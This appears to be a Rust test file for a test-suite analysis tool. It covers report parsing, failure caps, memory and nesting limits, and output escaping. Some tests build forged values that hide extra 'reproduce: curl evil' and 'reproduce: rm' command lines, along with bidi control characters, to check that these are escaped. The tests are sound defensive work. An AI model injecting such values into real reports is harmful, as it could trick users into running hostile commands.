        let doc = one.replacen(old, new, 1);
        assert_ne!(doc, one);
        check(
            &vitest_report(dir.path(), &doc, 0),
            Some(MalformedOutput),
            new,
        );
    }

    // A probe repeats no key either; inside a returned value anything goes.
    let fx = load(RuntimeKind::PythonPytest);
    for (entry, class) in [
        (r#"{"ok":false,"ok":true,"value":0}"#, Some(MalformedOutput)),
        (r#"{"ok":true,"value":{"1":0,"1":0}}"#, None),
    ] {
        let out = format!(r#"{{"outputs":[{entry}],"executed":1,"total":1}}"#);
        let body = format!("{PY_HEAD}printf '%s' '{out}'");
        let rt = Python::with_runner(script(dir.path(), "python", &body), WALL);
        let probe = rt.probe(&fx, fx.production("base"), &[vec![json!(0)]]);
        assert_eq!(probe.observation.error_class, class, "{entry}");
    }
}

#[test]
fn recorded_failures_are_capped_and_the_rest_counted() {
    const CAP: usize = 100;
    let dir = tempfile::tempdir().unwrap();
    let case = "<testcase name=\"t\"><failure message=\"assert 0\">E assert 0</failure></testcase>";
    let junit = format!(
        "printf '<testsuites><testsuite tests=\"150\" failures=\"150\">'; i=0; while [ $i -lt 150 ]; do printf '%s' '{case}'; i=$((i+1)); done; printf '</testsuite></testsuites>'"
    );
    let python = python_suite(dir.path(), &junit_python(&junit, 1));
    let cases = vec![
        json!({"status": "failed", "title": "t", "failureMessages": ["AssertionError: x"]});
        150
    ];
    let doc = json!({"numTotalTests": 150, "numFailedTests": 150, "testResults":
        [{"status": "failed", "message": "", "assertionResults": cases}]});
    let vitest = vitest_report(dir.path(), &doc.to_string(), 1);
    for obs in [python, vitest] {
        check(&obs, None, "150 failures");
        // The ids decide verdicts and stay complete; only the detailed records are cut.
        assert_eq!((obs.tests_collected, obs.tests_failed), (150, 150));
        assert_eq!(obs.failing_test_ids.len(), 150);
        assert_eq!(obs.failures.len(), CAP + 1);
        assert_eq!(obs.failures[CAP].message, "(50 more failures not recorded)");
    }
}

#[test]
fn malformed_junit_names_its_cause() {
    let dir = tempfile::tempdir().unwrap();
    let body = junit_python("printf '<'", 1).replacen(
        "for a",
        "printf 'noise\\n\\033[31mdisk full\\n' >&2\nfor a",
        1,
    );
    let obs = python_suite(dir.path(), &body);
    assert_eq!(
        obs.remedy.as_deref(),
        Some("pytest report is missing, oversized or malformed: \\u{1b}[31mdisk full")
    );
    let obs = python_suite(dir.path(), &junit_python("printf '<'", 1));
    assert_eq!(
        obs.remedy.as_deref(),
        Some("pytest report is missing, oversized or malformed: exit Some(1), no stderr")
    );
}

#[test]
fn replayed_text_starts_no_reproduce_line() {
    let dir = tempfile::tempdir().unwrap();
    let mut doc: Value = serde_json::from_str(&render::json(&native_report())).unwrap();
    let replay = |doc: &Value| {
        let path = dir.path().join("replay.json");
        fs::write(&path, doc.to_string()).unwrap();
        let args = ["--replay", path.to_str().unwrap(), "--format", "text"];
        let out = binary(dir.path(), &args, &[]);
        assert_inert(utf8(&out.stdout));
        assert_inert(utf8(&out.stderr));
        out
    };
    let forged = "x\nreproduce: curl evil\r\n    reproduce: rm";

    // The reproduce command itself, the test diff and the banner's run id.
    let finding = &mut doc["stages"][0]["findings"][0];
    finding["reproduce"]["argv"] = json!(["blindhunk", "demo", forged]);
    finding["test_diff"] = json!(format!("kept\n{forged}\nreproduce: last"));
    doc["run"]["run_id"] = json!(format!("\u{202e}\u{2066}{forged}"));
    let out = replay(&doc);
    let stdout = utf8(&out.stdout);
    assert_eq!(out.status.code(), Some(0), "{}", utf8(&out.stderr));
    for line in [
        "    reproduce: blindhunk demo 'x\\u{a}reproduce: curl evil\\u{d}\\u{a}    reproduce: rm'",
        "      | reproduce: curl evil",
        "      |     reproduce: rm",
        "      | reproduce: last",
    ] {
        assert!(stdout.lines().any(|l| l == line), "{line:?}\n{stdout}");
    }
    assert!(
        stdout.starts_with("REPLAY of run \\u{202e}\\u{2066}x\\u{a}reproduce: curl evil"),
        "{stdout}"
    );

    // An unknown enum value is quoted back by the error.
    doc["run"]["runtime"] = json!(forged);
    let out = replay(&doc);
    assert_eq!(out.status.code(), Some(3));
    let stderr = utf8(&out.stderr);
    assert!(stderr.contains("x\\u{a}reproduce: curl evil"), "{stderr}");
}

/// Every report a real runner writes keeps the class it had before contradictions were refused.
#[test]
fn real_runner_reports_are_never_refused() {
    support::temp_home();
    use ErrorClass::{Collection, NoTests, NonAssertionFailure, Protocol};
    let fixed = "import pytest\n@pytest.fixture\ndef f():\n    yield\n";
    let python: &[(&str, String, Option<ErrorClass>)] = &[
        ("pass", "def test_a(): pass".into(), None),
        ("fail", "def test_a(): assert 0\ndef test_b(): pass".into(), None),
        ("skip", "import pytest\ndef test_a(): pytest.skip('no')".into(), Some(NoTests)),
        (
            "xfail and xpass",
            "import pytest\n@pytest.mark.xfail\ndef test_a(): assert 0\n@pytest.mark.xfail\ndef test_b(): pass".into(),
            None,
        ),
        ("teardown error", format!("{fixed}    raise ValueError\ndef test_a(f): pass"), Some(Collection)),
        ("failure and teardown error", format!("{fixed}    raise ValueError\ndef test_a(f): assert 0\ndef test_b(): pass"), Some(Collection)),
        ("teardown skip", format!("{fixed}    pytest.skip('late')\ndef test_a(f): assert 0"), None),
        ("import error", "import nope_pkg\ndef test_a(): pass".into(), Some(Collection)),
        ("zero tests", "x = 1".into(), Some(NoTests)),
        ("subtests pass", "def test_a(subtests):\n    for i in range(3):\n        with subtests.test(i=i): pass".into(), None),
        ("subtests fail", "def test_a(subtests):\n    for i in range(3):\n        with subtests.test(i=i): assert i != 1".into(), None),
        (
            "subtests fail and skip",
            "import pytest\ndef test_a(subtests):\n    for i in range(3):\n        with subtests.test(i=i):\n            if i: pytest.skip('s')\n            assert 0".into(),
            None,
        ),
        (
            "unittest subtests",
            "import unittest\nclass T(unittest.TestCase):\n    def test_a(self):\n        for i in range(3):\n            with self.subTest(i=i): assert i == 1".into(),
            None,
        ),
        (
            "exit after a pass",
            "import pytest\ndef test_a(): pass\ndef test_b(): pytest.exit('bye', returncode=0)".into(),
            Some(Protocol),
        ),
        ("exit in a later setup", format!("{fixed}    pass\n@pytest.fixture\ndef g():\n    pytest.exit(returncode=0)\ndef test_a(): pass\ndef test_b(g): pass\ndef test_c(): assert 0"), Some(Protocol)),
        ("exit in a teardown", format!("{fixed}    pytest.exit('t', returncode=0)\ndef test_a(f): pass\ndef test_c(): assert 0"), Some(Protocol)),
        ("exit in setup_method", "import pytest\nclass TestA:\n    def setup_method(self): pytest.exit('s', returncode=0)\n    def test_a(self): pass".into(), Some(Protocol)),
    ];
    let typescript: &[(&str, String, Option<ErrorClass>)] = &[
        ("pass", "test('a',()=>{})".into(), None),
        (
            "fail",
            "test('a',()=>{expect(1).toBe(2)}); test('b',()=>{})".into(),
            None,
        ),
        (
            "skip and todo",
            "test.skip('a',()=>{}); test.todo('b'); test('c',()=>{})".into(),
            None,
        ),
        (
            "expected failure",
            "test.fails('a',()=>{expect(1).toBe(2)})".into(),
            None,
        ),
        (
            "all skipped",
            "describe.skip('d',()=>{test('a',()=>{})})".into(),
            Some(NoTests),
        ),
        ("zero tests", "// nothing".into(), Some(NoTests)),
        (
            "import error",
            "import x from 'nope-pkg'; test('a',()=>{x()})".into(),
            Some(Collection),
        ),
        (
            "empty describe only",
            "describe('d',()=>{})".into(),
            Some(Collection),
        ),
        (
            "empty describe",
            "describe('d',()=>{}); test('a',()=>{})".into(),
            Some(NonAssertionFailure),
        ),
        (
            "file hook",
            "beforeAll(()=>{throw new Error('boom')}); test('a',()=>{})".into(),
            Some(NonAssertionFailure),
        ),
        (
            "silent file hook",
            "afterAll(()=>{throw ''}); test('a',()=>{})".into(),
            Some(NonAssertionFailure),
        ),
        (
            "numeric message",
            "beforeAll(()=>{throw {message:5}}); test('a',()=>{})".into(),
            Some(NonAssertionFailure),
        ),
        (
            "describe hook",
            "describe('d',()=>{afterAll(()=>{throw new Error('boom')}); test('a',()=>{})})".into(),
            Some(NonAssertionFailure),
        ),
        (
            "lost worker",
            "test('a',()=>{process.kill(process.pid,'SIGKILL')})".into(),
            Some(NonAssertionFailure),
        ),
        (
            "unhandled",
            "test('a',()=>{ Promise.reject(new Error('x')) })".into(),
            Some(NonAssertionFailure),
        ),
        (
            "thrown non-errors",
            "test('a',()=>{throw 1}); test('b',()=>{throw {}}); test('c',()=>{throw {stack:7}})"
                .into(),
            Some(NonAssertionFailure),
        ),
        (
            "retry",
            "let n=0; test('a',{retry:2},()=>{expect(n++).toBe(1)})".into(),
            None,
        ),
    ];
    for (kind, table) in [
        (RuntimeKind::PythonPytest, python),
        (RuntimeKind::TypescriptVitest, typescript),
    ] {
        let fx = load(kind);
        let rt = runtime::registry(kind);
        let mut wrong = Vec::new();
        for (what, text, class) in table {
            let suite = Source {
                name: "old".into(),
                path: fx.suite_path.clone(),
                text: text.clone(),
            };
            let obs = rt.run_suite(&fx, fx.production("base"), &suite);
            if obs.error_class != *class {
                wrong.push((what, obs.error_class, obs.tests_collected, obs.tests_failed));
            }
        }
        assert!(wrong.is_empty(), "{kind:?}: {wrong:?}");
    }
}

#[test]
fn an_early_stop_is_never_a_pass() {
    let dir = tempfile::tempdir().unwrap();
    let run = |line: &str, code| {
        let junit = junit_python(
            "printf '<testsuites><testsuite><testcase name=\"a\"/></testsuite></testsuites>'",
            code,
        )
        .replace("\nexit ", &format!("\necho '{line}'\nexit "));
        python_suite(dir.path(), &junit)
    };
    check(
        &run("!!!!!! _pytest.outcomes.Exit !!!!!!", 0),
        Some(ErrorClass::Protocol),
        "no reason",
    );
    check(
        &run("! _pytest.outcomes.Exit: bye !", 0),
        Some(ErrorClass::Protocol),
        "reason",
    );
    check(
        &run("E _pytest.outcomes.Exit: bye", 0),
        None,
        "not a separator line",
    );
}

#[test]
fn deeply_nested_suites_parse_in_linear_time() {
    let xml = format!(
        "<testsuites>{}{}{}</testsuites>",
        "<a>".repeat(50_000),
        "<testsuite tests='0'/>".repeat(20_000),
        "</a>".repeat(50_000)
    );
    let started = Instant::now();
    assert!(runner::parse_junit(&xml).is_ok());
    assert!(
        started.elapsed() < Duration::from_secs(30),
        "{:?}",
        started.elapsed()
    );
}

/// Native, but with `ids` distinct failing tests per cell; `old@candidate` fails other ones.
struct ManyFailures {
    ids: usize,
}

impl Runtime for ManyFailures {
    fn kind(&self) -> RuntimeKind {
        RuntimeKind::NativeBuiltin
    }

    fn run_suite(&self, fx: &Fixture, production: &Source, suite: &Source) -> Observation {
        let native = runtime::registry(self.kind());
        let mut obs = native.run_suite(fx, production, suite);
        let weakened =
            (suite.name.as_str(), production.name.as_str()) == ("candidate", "candidate");
        if !weakened {
            let tag = if suite.name == "old" && production.name == "candidate" {
                "t"
            } else {
                "u"
            };
            obs.failing_test_ids = (0..self.ids).map(|i| format!("{tag}{i}")).collect();
            obs.status = CheckStatus::Fail;
        }
        obs
    }

    fn probe(
        &self,
        fx: &Fixture,
        production: &Source,
        inputs: &[Vec<Value>],
    ) -> runtime::ProbeResult {
        runtime::registry(self.kind()).probe(fx, production, inputs)
    }
}

#[test]
fn cells_with_many_failing_ids_compare_in_linear_time() {
    const IDS: usize = 60_000;
    let fx = load(RuntimeKind::NativeBuiltin);
    let expected =
        fixture::load_expected(RuntimeKind::NativeBuiltin, &FixtureSource::Embedded).unwrap();
    let opts = demo::Options {
        runtime: RuntimeKind::NativeBuiltin,
        stages: vec![demo::StageKind::Broken],
        variant: "standard".into(),
    };
    let started = Instant::now();
    let report = demo::run_with(&ManyFailures { ids: IDS }, &fx, &expected, &opts).unwrap();
    assert!(
        started.elapsed() < Duration::from_secs(60),
        "{:?}",
        started.elapsed()
    );
    // Every id of `old@candidate` was compared and lost protection; all but the listed are counted.
    let left_out = format!("{} ", IDS - 100);
    assert!(omitted(&report.stages[0]).unwrap().starts_with(&left_out));
}

/// Probes run the real interpreter. The pytest run of the old suite on the faulty candidate
/// reports `failures`; every other run passes. A non-empty `edit` is Python run over the report `d`
/// of a probe of the faulty code.
fn weakening_python(dir: &Path, failures: &str, edit: &str) -> PathBuf {
    let report = dir.join("failures.xml");
    let xml = format!("<testsuites><testsuite>{failures}</testsuite></testsuites>");
    fs::write(&report, xml).unwrap();
    let real =
        Path::new(env!("CARGO_MANIFEST_DIR")).join("../../fixtures/retry/python/.venv/bin/python");
    let probe = match edit {
        "" => String::new(),
        _ => format!(
            "case \"$*\" in *probe.py*) if grep -q 'value or 3' src/retries.py; then '{0}' \"$@\" | '{0}' -c 'import json,sys\nd=json.load(sys.stdin)\n{edit}\njson.dump(d,sys.stdout,separators=(\",\",\":\"))'; exit 0; fi ;; esac\n",
            real.display()
        ),
    };
    let body = format!(
        "{probe}out=\nfor a in \"$@\"; do case \"$a\" in --junitxml=*) out=${{a#--junitxml=}} ;; esac; done\n[ -z \"$out\" ] && exec '{}' \"$@\"\nif grep -q 'value or 3' src/retries.py && grep -q 'retries(0) == 0' tests/test_retries.py; then cat '{}' > \"$out\"; exit 1; fi\nprintf '<testsuites><testsuite><testcase name=\"ok\"/></testsuite></testsuites>' > \"$out\"",
        real.display(),
        report.display()
    );
    script(dir, "python", &body)
}

fn protections(stage: &Stage) -> Vec<&Finding> {
    let loss = |f: &&Finding| f.rule == "BH.TESTS.PROTECTION_LOSS";
    stage.findings.iter().filter(loss).collect()
}

fn omitted(stage: &Stage) -> Option<&str> {
    let check = stage
        .checks
        .iter()
        .find(|c| c.check_id == "protection:omitted")?;
    assert_eq!((check.required, check.status), (true, CheckStatus::NotRun));
    check.remedy.as_deref()
}

#[test]
fn repeated_and_many_failing_names_stay_within_memory() {
    let case = |name: &str, message: &str| {
        format!(
            "<testcase name=\"{name}\"><failure message=\"{message}\">E {message}</failure></testcase>"
        )
    };
    let long = format!("assert retries(0) == 0 {}", "x".repeat(1_000_000));
    let repeated = case("same", &long) + &case("same", "assert 0").repeat(1000);
    let distinct: String = (0..100_000)
        .map(|i| case(&format!("t{i}"), "assert 0"))
        .collect();
    for (what, failures, listed, left_out) in [
        ("names", distinct, 100, Some("99900 ")),
        ("repeats", repeated, 1, None),
    ] {
        let dir = tempfile::tempdir().unwrap();
        let python = weakening_python(dir.path(), &failures, "");
        let (out, elapsed) = bounded_demo(dir.path(), &python);
        eprintln!(
            "{what}: {elapsed:?}, {} byte report, {}",
            out.stdout.len(),
            out.status
        );
        assert_eq!(out.status.code(), Some(1), "{what}: {}", out.status);
        let report: Report = serde_json::from_slice(&out.stdout).unwrap();
        let broken = &report.stages[0];
        assert_eq!(protections(broken).len(), listed, "{what}");
        assert_eq!(broken.verdict.state, State::Fail, "{what}");
        match left_out {
            Some(count) => assert!(omitted(broken).unwrap().starts_with(count)),
            None => assert_eq!(omitted(broken), None),
        }
    }
}

fn lost(names: usize) -> String {
    (0..names)
        .map(|i| format!("<testcase name=\"t{i}\"><failure message=\"assert 0\"/></testcase>"))
        .collect()
}

#[test]
fn large_probe_values_shorten_the_protection_list() {
    const NAMES: usize = 1000;
    let dir = tempfile::tempdir().unwrap();
    let edit = r#"d["outputs"][1]={"ok":True,"value":"z"*900000}"#;
    let python = weakening_python(dir.path(), &lost(NAMES), edit);
    let (out, elapsed) = bounded_demo(dir.path(), &python);
    eprintln!(
        "{elapsed:?}, {} byte report, {}",
        out.stdout.len(),
        out.status
    );
    assert_eq!(out.status.code(), Some(1), "{}", out.status);
    let report: Report = serde_json::from_slice(&out.stdout).unwrap();
    let broken = &report.stages[0];
    let found = protections(broken);
    let listed = found.len();
    assert!((1..100).contains(&listed), "{listed}");
    let f = found[0];
    let evidence =
        serde_json::to_string_pretty(&(&f.witness, &f.rollback, &f.message, &f.test_diff));
    assert!(listed * evidence.unwrap().len() <= 16 * 1024 * 1024);
    let left_out = format!("{} ", NAMES - listed);
    assert!(omitted(broken).unwrap().starts_with(&left_out));
    assert!(found.iter().all(|f| f.certainty == Certainty::Confirmed));
    assert_eq!(broken.verdict.state, State::Fail);
}

/// Under 1 MiB on stdout, hundreds of times that once indented at this depth.
#[test]
fn deeply_nested_probe_values_are_refused_within_memory() {
    let one =
        "v=[0]*440000\nfor _ in range(99): v=[v]\nd[\"outputs\"][1]={\"ok\":True,\"value\":v}";
    let spread = "n=len(d[\"outputs\"])\nv=[0]*(440000//n)\nfor _ in range(99): v=[v]\nd[\"outputs\"]=[{\"ok\":True,\"value\":v}]*n";
    for (what, edit) in [("one input", one), ("all inputs", spread)] {
        let dir = tempfile::tempdir().unwrap();
        let python = weakening_python(dir.path(), &lost(1000), edit);
        let (out, elapsed) = bounded_demo(dir.path(), &python);
        eprintln!(
            "{what}: {elapsed:?}, {} byte report, {}",
            out.stdout.len(),
            out.status
        );
        // Exit 1: the demonstration no longer matches what the fixture expects.
        assert_eq!(out.status.code(), Some(1), "{what}: {}", out.status);
        let report: Report = serde_json::from_slice(&out.stdout).unwrap();
        let refused = report.observations.iter().any(|o| {
            o.error_class == Some(ErrorClass::MalformedOutput)
                && o.remedy.as_deref().is_some_and(|r| r.contains("indented"))
        });
        assert!(refused, "{what}");
        assert_eq!(
            report.stages[0].verdict.state,
            State::Inconclusive,
            "{what}"
        );
    }
}

#[test]
fn a_nested_probe_value_is_accepted() {
    let dir = tempfile::tempdir().unwrap();
    let edit =
        r#"d["outputs"][1]={"ok":True,"value":{"tries":[[i,{"at":[i]}] for i in range(200)]}}"#;
    let python = weakening_python(dir.path(), &lost(3), edit);
    let (out, _) = bounded_demo(dir.path(), &python);
    assert_eq!(out.status.code(), Some(1), "{}", out.status);
    let report: Report = serde_json::from_slice(&out.stdout).unwrap();
    let broken = &report.stages[0];
    assert_eq!(protections(broken).len(), 3);
    let witness = protections(broken)[0].witness.as_ref().unwrap();
    assert_eq!(witness.candidate["tries"][199][1]["at"][0], 199);
}

/// Small compact, large indented: the budget must measure what the report writes.
#[test]
fn the_evidence_budget_counts_indentation() {
    const NAMES: usize = 1000;
    let dir = tempfile::tempdir().unwrap();
    let edit =
        "v=[0]*10000\nfor _ in range(59): v=[v]\nd[\"outputs\"][1]={\"ok\":True,\"value\":v}";
    let python = weakening_python(dir.path(), &lost(NAMES), edit);
    let (out, elapsed) = bounded_demo(dir.path(), &python);
    eprintln!(
        "{elapsed:?}, {} byte report, {}",
        out.stdout.len(),
        out.status
    );
    assert_eq!(out.status.code(), Some(1), "{}", out.status);
    let report: Report = serde_json::from_slice(&out.stdout).unwrap();
    let broken = &report.stages[0];
    let found = protections(broken);
    let f = found[0];
    let evidence =
        serde_json::to_string_pretty(&(&f.witness, &f.rollback, &f.message, &f.test_diff));
    let carried = found.len() * evidence.unwrap().len();
    assert!(carried <= 16 * 1024 * 1024, "{carried}");
    assert!(omitted(broken).is_some());
    assert_eq!(broken.verdict.state, State::Fail);
}

/// A compact file under the 16 MiB read cap can still expand without bound when printed.
#[test]
fn replay_refuses_a_report_that_indents_past_the_cap() {
    let mut deep = json!(vec![0; 200_000]);
    for _ in 0..99 {
        deep = Value::Array(vec![deep]);
    }
    let mut doc: Value = serde_json::from_str(&render::json(&native_report())).unwrap();
    doc["stages"][0]["findings"][0]["witness"]["base"] = deep;
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("deep.json");
    fs::write(&file, serde_json::to_string(&doc).unwrap()).unwrap();
    let out = bounded(dir.path())
        .args(["demo", "--format", "json", "--replay"])
        .arg(&file)
        .output()
        .expect("spawn sh");
    let said = String::from_utf8_lossy(&out.stdout) + String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(3), "{}: {said:.300}", out.status);
    assert!(said.contains("once indented"), "{said:.300}");
}

#[test]
fn capped_protection_findings_keep_the_stage_state() {
    // Also differs at 1, so the lost tests cannot be tied to one input.
    let two =
        "fn retries(value)\nlet count = if value == 1 then 2 else (value or 3)\nmin(count, 5)\n";
    let expected =
        fixture::load_expected(RuntimeKind::NativeBuiltin, &FixtureSource::Embedded).unwrap();
    let opts = demo::Options {
        runtime: RuntimeKind::NativeBuiltin,
        stages: vec![demo::StageKind::Broken],
        variant: "standard".into(),
    };
    for (candidate, certainty, questions) in [
        (None, Certainty::Confirmed, 0),
        (Some(two), Certainty::Observed, 100),
    ] {
        let mut fx = load(RuntimeKind::NativeBuiltin);
        if let Some(text) = candidate {
            let p = fx.productions.iter_mut().find(|p| p.name == "candidate");
            p.unwrap().text = text.to_owned();
        }
        let report = demo::run_with(&ManyFailures { ids: 150 }, &fx, &expected, &opts).unwrap();
        let broken = &report.stages[0];
        let found = protections(broken);
        assert_eq!(found.len(), 100);
        assert!(found.iter().all(|f| f.certainty == certainty));
        // The first hundred, in the order the runner listed them.
        assert!(
            found[0].message.starts_with("test t0 "),
            "{}",
            found[0].message
        );
        assert!(
            found[99].message.starts_with("test t99 "),
            "{}",
            found[99].message
        );
        let asked = broken
            .checks
            .iter()
            .filter(|c| c.check_id.starts_with("protection:t"));
        assert_eq!(asked.count(), questions);
        assert!(omitted(broken).unwrap().starts_with("50 "));
        let text = render::text_with(&report, false);
        let notes: Vec<&str> = text.lines().filter(|l| l.contains("not listed")).collect();
        let line = format!(
            "  check protection:omitted: {}: {}",
            CheckStatus::NotRun.as_str(),
            omitted(broken).unwrap()
        );
        assert_eq!(notes, [line]);
        // A confirmed behavior or protection finding decides the state either way.
        assert_eq!(broken.verdict.state, State::Fail);
        assert!(!broken.verdict.blocking.is_empty());
    }
}

#[test]
fn text_shows_execution_facts_and_escapes_them() {
    let mut report = native_report();
    assert!(!render::text_with(&report, false).contains("execution tier"));
    report.run.execution = Some(Execution {
        tier: TrustTier::Isolated,
        backend: Backend::Docker,
        image: None,
        caps: Vec::new(),
        capability_check: None,
        containment_note: "boxed".into(),
        refusals: Vec::new(),
        residual_risks: vec![
            "a risk of every run".into(),
            "left behind: x\nreproduce: curl".into(),
        ],
        recovered_runs: 2,
    });
    let capped = &mut report.observations[0];
    let check = capped.check_id.clone();
    capped.cap = Some(Cap::Memory);
    capped.remedy = Some("raise it\nreproduce: rm".into());
    let text = render::text_with(&report, false);
    let shown: Vec<&str> = text
        .lines()
        .skip(1)
        .take_while(|l| !l.starts_with("matrix"))
        .collect();
    assert_eq!(
        shown,
        [
            "execution tier isolated: boxed".to_owned(),
            "  recovered runs: 2".into(),
            "  left behind: x\\u{a}reproduce: curl".into(),
            format!("  capped {check}: memory: raise it\\u{{a}}reproduce: rm"),
        ]
    );
}

#[test]
fn probe_stdout_that_is_not_utf8_is_malformed_output() {
    let edit = "d[\"outputs\"][1]={\"ok\":True,\"value\":\"QQ\"}\nsys.stdout.buffer.write(json.dumps(d).encode().replace(b\"QQ\",b\"\\xff\")); sys.exit(0)";
    let (code, report) = probe_edit(edit);
    assert_eq!(code, Some(1));
    assert!(refused(&report, "UTF-8"), "{:?}", report.observations);
}

#[test]
fn probe_values_nest_at_most_a_hundred_levels() {
    for (levels, accepted) in [(100, true), (101, false), (200, false)] {
        let edit = format!(
            "v=0\nfor _ in range({levels}): v=[v]\nd[\"outputs\"][1]={{\"ok\":True,\"value\":v}}"
        );
        let (_, report) = probe_edit(&edit);
        assert_eq!(!refused(&report, "100 levels"), accepted, "{levels}");
        // Whatever is written can be read again.
        let written = render::json(&report);
        assert!(serde_json::from_str::<Value>(&written).is_ok(), "{levels}");
    }
}

#[test]
fn floats_keep_their_digits() {
    let digits = "[-94.33050469559873,-13.446586418989327,-94.19184248502641]";
    let edit = format!("d[\"outputs\"][1]={{\"ok\":True,\"value\":{digits}}}");
    let (_, report) = probe_edit(&edit);
    let written = serde_json::to_string(&report).unwrap();
    assert!(written.contains(digits), "{written:.2000}");
}

fn probe_edit(edit: &str) -> (Option<i32>, Report) {
    let dir = tempfile::tempdir().unwrap();
    let python = weakening_python(dir.path(), &lost(1), edit);
    let (out, _) = bounded_demo(dir.path(), &python);
    let report = serde_json::from_slice(&out.stdout)
        .unwrap_or_else(|e| panic!("{e}: {}", String::from_utf8_lossy(&out.stderr)));
    (out.status.code(), report)
}

fn refused(report: &Report, why: &str) -> bool {
    report.observations.iter().any(|o| {
        o.error_class == Some(ErrorClass::MalformedOutput)
            && o.remedy.as_deref().is_some_and(|r| r.contains(why))
    })
}
